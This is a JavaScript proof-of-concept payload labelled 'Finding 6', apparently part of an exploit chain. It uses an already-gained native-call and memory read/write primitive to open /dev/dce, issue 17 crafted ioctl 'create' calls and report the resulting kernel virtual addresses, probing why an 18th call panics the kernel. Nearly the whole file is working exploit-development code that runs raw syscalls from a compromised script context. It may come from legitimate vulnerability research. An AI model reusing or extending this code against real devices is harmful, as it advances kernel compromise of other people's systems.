// Finding 6 — W1a-diagnostic 2: VA packing of 17 live EOPs (safe run).
//
// poc_main cannot issue syscalls (native_call's stack capture there yields a bogus
// return slot -> NATIVE_RETURN_ADDRESS), so the creates stay in the plan and
// poc_main only reads results. 17 creates is the proven-safe count, so this run
// cannot panic and every VA is reported.
//
// What it decides: whether the 18-create panic is a count guard (VAs densely
// packed / reused) or address-space pressure (VAs march to a region end).
//
// Swap over payload.js. Restore anything with: cp <file> payload.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
// O_RDWR (= 2) comes from core.js — do NOT redeclare (shared global scope).
const DCE_IOCTL = 0xc0588212;
const N_CREATE = 17; // proven safe (18 panics)

let ceil = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function mk_arg(op, id) {
  const a = malloc(0x58);
  for (let i = 0; i < 0x58; i += 8) write64(a + i, 0); // _IOWR copies out; pre-zero
  write32(a + 0x00, op);
  write32(a + 0x04, id << 8); // flags/id word: id = (F>>8)&0x3f, gate tests 0x3000
  return a;
}

function poc_run() {
  const backing = native_context.stage.backing;
  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const args = [];
  for (let k = 0; k < N_CREATE; k++) args.push(mk_arg(0, 0x10 + k));

  const open = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  open.socket = true;
  const calls = [open];
  for (const arg of args) {
    const c = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, arg]);
    c.fd = true;
    calls.push(c);
  }
  // slots: 0 getpid, 1 open, 2.. creates
  ceil = { first: 2, off: args.map((a) => a - backing) };
  return calls;
}

function ceil_q(off) {
  const lo = stage_view.getUint32(off, true);
  const hi = stage_view.getUint32(off + 4, true);
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!ceil) {
    beacon('CEIL', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(1);
  beacon('CEIL', `open=${fd}`);
  flush_beacons();

  let ok = 0;
  let prev = -1n;
  let first = -1n;
  let last = -1n;
  for (let k = 0; k < N_CREATE; k++) {
    const ret = slot(ceil.first + k);
    const va = ceil_q(ceil.off[k] + 0x08);
    const sz = ceil_q(ceil.off[k] + 0x10);
    if (ret === 0) ok++;
    if (k === 0) first = va;
    last = va;
    const step = prev < 0n ? 0n : va - prev;
    prev = va;
    beacon(
      'CEIL',
      `k=${k} id=0x${(0x10 + k).toString(16)} ret=${ret} va=0x${va.toString(16)} step=0x${step.toString(16)} size=0x${sz.toString(16)}`,
    );
    flush_beacons();
  }
  beacon('CEIL', `summary ok=${ok}/${N_CREATE} first=0x${first.toString(16)} last=0x${last.toString(16)} span=0x${(last - first).toString(16)}`);
  flush_beacons();
}
